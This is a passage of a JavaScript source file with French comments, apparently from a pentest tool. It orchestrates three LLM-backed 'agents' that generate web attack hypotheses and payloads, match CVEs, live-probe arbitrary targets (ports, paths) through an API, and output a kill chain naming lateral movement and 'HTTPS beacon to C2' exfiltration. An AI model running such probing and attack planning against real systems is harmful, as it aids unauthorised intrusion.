    const m = cleaned.match(/\{[\s\S]*\}/);
    if (m) { try { return JSON.parse(m[0]); } catch (e2) { return null; } }
    return null;
  }
}

// ─── Think : point d'entrée unifié ───────────────────────────────────────
// Options :
//   - llm:    true (défaut) = tente amplification LLM (OpenRouter → Ollama)
//             false = heuristique seule (le plus rapide, < 100ms)
//   - budget: temps max total autorisé pour LLM en ms (défaut 8000)
//             au-delà, on retourne l'heuristique seule
//   - useCache: true (défaut) = réutilise résultat < 10 min
async function think({ agentId, context, model, llm = true, useCache = true, budget = 8000 }) {
  const agent = AGENTS[agentId];
  if (!agent) return { error: 'agent inconnu : ' + agentId };

  const key = cacheKey(agentId, context);
  if (useCache) {
    const cached = cacheGet(key);
    if (cached) return { ...cached, cached: true };
  }

  const t0 = Date.now();
  // 1. Heuristique TOUJOURS calculée (sub-100ms, intelligente, actionnable)
  const h = HEURISTICS[agentId](context);
  h.totalMs = Date.now() - t0;

  // 2. Si LLM demandé + budget dispo + backend probablement up : amplifier
  if (!llm) {
    h.llm_amplified = false; h.llm_source = null; h.llm_skipped = 'disabled';
    if (useCache) cacheSet(key, h);
    return h;
  }

  // Skip rapide si on sait que tous les backends sont KO (évite timeouts répétés)
  if (!llmAvailable('openrouter') && !llmAvailable('ollama')) {
    h.llm_amplified = false; h.llm_source = null; h.llm_skipped = 'all-backends-down';
    if (useCache) cacheSet(key, h);
    return h;
  }

  let llmResult = null, llmSource = null;
  const perBackendBudget = Math.max(2000, Math.floor(budget / 2));

  // OpenRouter en premier (cloud, rapide si clé valide)
  if (llmAvailable('openrouter')) {
    const or = await callOpenRouter(agent, context, model, perBackendBudget);
    if (or && !or.error && or.status < 400) {
      const parsed = tryParseJson(extractLLMContent(or));
      if (parsed) { llmResult = parsed; llmSource = 'openrouter:' + (model || process.env.OPENROUTER_MODEL || 'default'); }
    }
  }

  // Fallback Ollama local — seulement si budget restant
  const remaining = budget - (Date.now() - t0);
  if (!llmResult && remaining > 2000 && llmAvailable('ollama')) {
    const ol = await callOllama(agent, context, process.env.OLLAMA_MODEL, Math.min(remaining, perBackendBudget));
    if (ol && !ol.error && ol.status < 400) {
      const parsed = tryParseJson(extractLLMContent(ol));
      if (parsed) { llmResult = parsed; llmSource = 'ollama:' + (process.env.OLLAMA_MODEL || 'llama3.2:latest'); }
    }
  }

  // 3. Merge : heuristique = socle garanti, LLM = amplification optionnelle
  const merged = { ...h };
  if (llmResult) {
    merged.llm_amplified = true;
    merged.llm_source = llmSource;
    if (Array.isArray(llmResult.hypothesis)) merged.hypothesis = [...new Set([...(h.hypothesis || []), ...llmResult.hypothesis])].slice(0, 12);
    if (Array.isArray(llmResult.payloads)) merged.payloads = [...(h.payloads || []), ...llmResult.payloads.slice(0, 4)];
    if (Array.isArray(llmResult.next_steps)) merged.next_steps = [...new Set([...(h.next_steps || []), ...llmResult.next_steps])].slice(0, 12);
    if (llmResult.reasoning) merged.reasoning = h.reasoning + ' | LLM: ' + String(llmResult.reasoning).slice(0, 300);
    merged.confidence = Math.min(99, (h.confidence || 0) + 10);
  } else {
    merged.llm_amplified = false;
    merged.llm_source = null;
    merged.llm_skipped = !llmAvailable('openrouter') && !llmAvailable('ollama') ? 'no-backend' : 'no-valid-response';
  }

  merged.totalMs = Date.now() - t0;
  if (useCache) cacheSet(key, merged);
  return merged;
}

// ─── État public des backends LLM (debug/UI) ─────────────────────────────
function llmStatus() {
  return {
    openrouter: { ...LLM_STATE.openrouter, hasKey: !!process.env.OPENROUTER_API_KEY },
    ollama: { ...LLM_STATE.ollama, model: process.env.OLLAMA_MODEL || 'llama3.2:latest' },
    cooldown_ms: LLM_COOLDOWN
  };
}

// ─── Trio-think avec PROBE LIVE optionnel ────────────────────────────────
// Si probe:true + target URL, fait d'abord un vrai probe HTTP+scan+paths
// pour nourrir les agents en contexte REEL (techno, ports, chemins exposés,
// risques auto-scorés). Change complètement la qualité de l'output.
async function trioThink({ context, model, llm = true, useCache = true, budget = 8000, probe = false, probeMode = 'quick' }) {
  const t0 = Date.now();

  // Probe live si demandé + target résolvable (modes : quick=rapide, deep=complet)
  let probed = null;
  if (probe && liveProbe) {
    const tgt = (typeof context === 'object' && context && context.target) || (typeof context === 'string' ? context : null);
    if (tgt) {
      try {
        const probeOpts = probeMode === 'deep'
          ? { paths: 'all', ports: 'top', timeout: 4000, totalBudget: 25000 }
          : { paths: 'quick', ports: 'quick', timeout: 3000, totalBudget: 10000 };
        probed = await liveProbe.fullProbe(tgt, probeOpts);
        // Fusion dans le contexte : services + technos + framework + waf + risks
        if (probed && !probed.error) {
          const ctxEnriched = Object.assign({}, typeof context === 'object' ? context : { target: tgt }, {
            services: [...new Set([
              ...((typeof context === 'object' && context && context.services) || []),
              ...(probed.services || []).map(s => s.service + ':' + s.port),
              ...(probed.technologies || [])
            ])],
            framework: probed.framework || (typeof context === 'object' && context && context.framework),
            waf: probed.waf || (typeof context === 'object' && context && context.waf),
            hostname: probed.hostname,
            found_paths: probed.found_paths,
            findings: (probed.risks || []).map(r => ({ title: r.title, severity: r.severity, category: 'live-probe' }))
          });
          context = ctxEnriched;
        }
      } catch (e) { probed = { error: e.message }; }
    }
  }

  // Phase 1 : SHADOW + CIPHER en parallèle (ils voient le contexte probe)
  const [shadow, cipher] = await Promise.all([
    think({ agentId: 'shadow', context, model, llm, useCache, budget }),
    think({ agentId: 'cipher', context, model, llm, useCache, budget })
  ]);

  // Phase 2 : ORACLE reçoit un contexte ENRICHI avec les findings projetés
  // par SHADOW (hypothèses web) et les CVE matchées par CIPHER. Change
  // complètement le score global — ORACLE ne travaille plus à l'aveugle.
  const projectedFindings = [];
  (cipher.matched_cves || []).forEach(c => {
    projectedFindings.push({
      id: c.cve, title: c.name, severity: c.severity, cvss: c.cvss,
      cve: c.cve, category: 'infra',
      remediation: `Patch ${c.product || 'vendor'} ≥ dernière version`,
      mitre: 'T1190'
    });
  });
  (shadow.hypothesis || []).forEach((h, i) => {
    projectedFindings.push({
      id: 'WEB-' + (i+1), title: h,
      severity: /xss|sqli|rce/i.test(h) ? 'high' : 'medium',
      category: 'web'
    });
  });
  if (probed && probed.risks) {
    probed.risks.forEach(r => projectedFindings.push({
      title: r.title, severity: r.severity, category: 'probe'
    }));
  }

  const oracleCtx = Object.assign(
    {}, typeof context === 'object' ? context : { target: context },
    { findings: projectedFindings, inherited_from: { shadow_hyp: (shadow.hypothesis||[]).length, cipher_cves: (cipher.matched_cves||[]).length } }
  );
  const oracle = await think({ agentId: 'oracle', context: oracleCtx, model, llm, useCache, budget });

  // Synthèse unifiée : ce que les 3 cerveaux disent ensemble
  const p = parseContext(context);
  const synthesis = {
    target: p.hostname || p.target || 'inconnu',
    fingerprint: { os: p.os, services: p.services, framework: p.framework, waf: p.waf, params: p.params.length },
    consensus: {
      web_vectors: shadow.hypothesis && shadow.hypothesis.length,
      infra_vectors: cipher.matched_cves && cipher.matched_cves.length,
      risk_grade: oracle.executive_summary && oracle.executive_summary.grade,
      risk_score: oracle.executive_summary && oracle.executive_summary.score
    },
    kill_chain: [
      shadow.payloads && shadow.payloads[0] ? `Init: XSS/SQLi via ${shadow.payloads[0].category}` : 'Init: recon & fuzz',
      cipher.matched_cves && cipher.matched_cves[0] ? `Pivot: ${cipher.matched_cves[0].cve} (${cipher.matched_cves[0].name})` : 'Pivot: priv-esc générique',
      'Lateral: BloodHound/SSH-keys/cred-reuse',
      'Exfil: HTTPS beacon to C2'
    ],
    top_priorities: [
      ...(cipher.matched_cves || []).filter(c => c.exploit_public && c.severity === 'critical').slice(0, 3).map(c => `[CRIT] ${c.cve} ${c.name}`),
      ...(shadow.hypothesis || []).slice(0, 2).map(h => `[WEB] ${h}`),
      ...(oracle.executive_summary && oracle.executive_summary.recommendation ? ['[RISK] ' + oracle.executive_summary.recommendation] : [])
    ].slice(0, 6),
    confidence: Math.round(((shadow.confidence || 0) + (cipher.confidence || 0) + (oracle.confidence || 0)) / 3),
    llm_amplified: !!(shadow.llm_amplified || cipher.llm_amplified || oracle.llm_amplified),
    totalMs: Date.now() - t0
  };

  return { synthesis, probed, shadow, cipher, oracle, timestamp: new Date().toISOString() };
}

// ─── Routes Fastify ──────────────────────────────────────────────────────
function registerRoutes(app) {
  app.get('/api/agents/senior', async () => ({
    agents: Object.values(AGENTS).map(a => ({
      id: a.id, codename: a.codename, role: a.role, focus: a.focus,
      years: a.years, background: a.background
    }))
  }));
  app.get('/api/agents/senior/:id', async (req) => {
    const a = AGENTS[req.params.id];
    return a ? { id: a.id, codename: a.codename, role: a.role, focus: a.focus, years: a.years, background: a.background, system: a.system } : { error: 'agent inconnu' };
  });
  app.post('/api/agents/senior/:id/think', async (req) => think({
    agentId: req.params.id,
    context: req.body && req.body.context,
    model: req.body && req.body.model,
    llm: req.body ? req.body.llm !== false : true,
    useCache: req.body ? req.body.useCache !== false : true,
    budget: (req.body && req.body.budget) || 8000
  }));
  app.post('/api/agents/senior/trio', async (req) => trioThink({
    context: req.body && req.body.context,
    model: req.body && req.body.model,
    llm: req.body ? req.body.llm !== false : true,
    useCache: req.body ? req.body.useCache !== false : true,
    budget: (req.body && req.body.budget) || 8000,
    probe: !!(req.body && req.body.probe),
    probeMode: (req.body && req.body.probeMode) || 'quick'
  }));
  app.post('/api/agents/senior/cache/clear', async () => { CACHE.clear(); return { cleared: true }; });
  app.get('/api/agents/senior/cache/stats', async () => ({ entries: CACHE.size, ttl_ms: CACHE_TTL }));
  app.get('/api/agents/senior/llm-status', async () => llmStatus());
  app.post('/api/agents/senior/llm-reset', async () => {
    Object.values(LLM_STATE).forEach(s => { s.tested = false; s.available = null; s.failures = 0; });
    return { reset: true };
  });
}

module.exports = {
  AGENTS, SHADOW, CIPHER, ORACLE,
  parseContext, heuristicShadow, heuristicCipher, heuristicOracle,
  callOpenRouter, callOllama, pingOllama, llmStatus,
  think, trioThink, registerRoutes
};
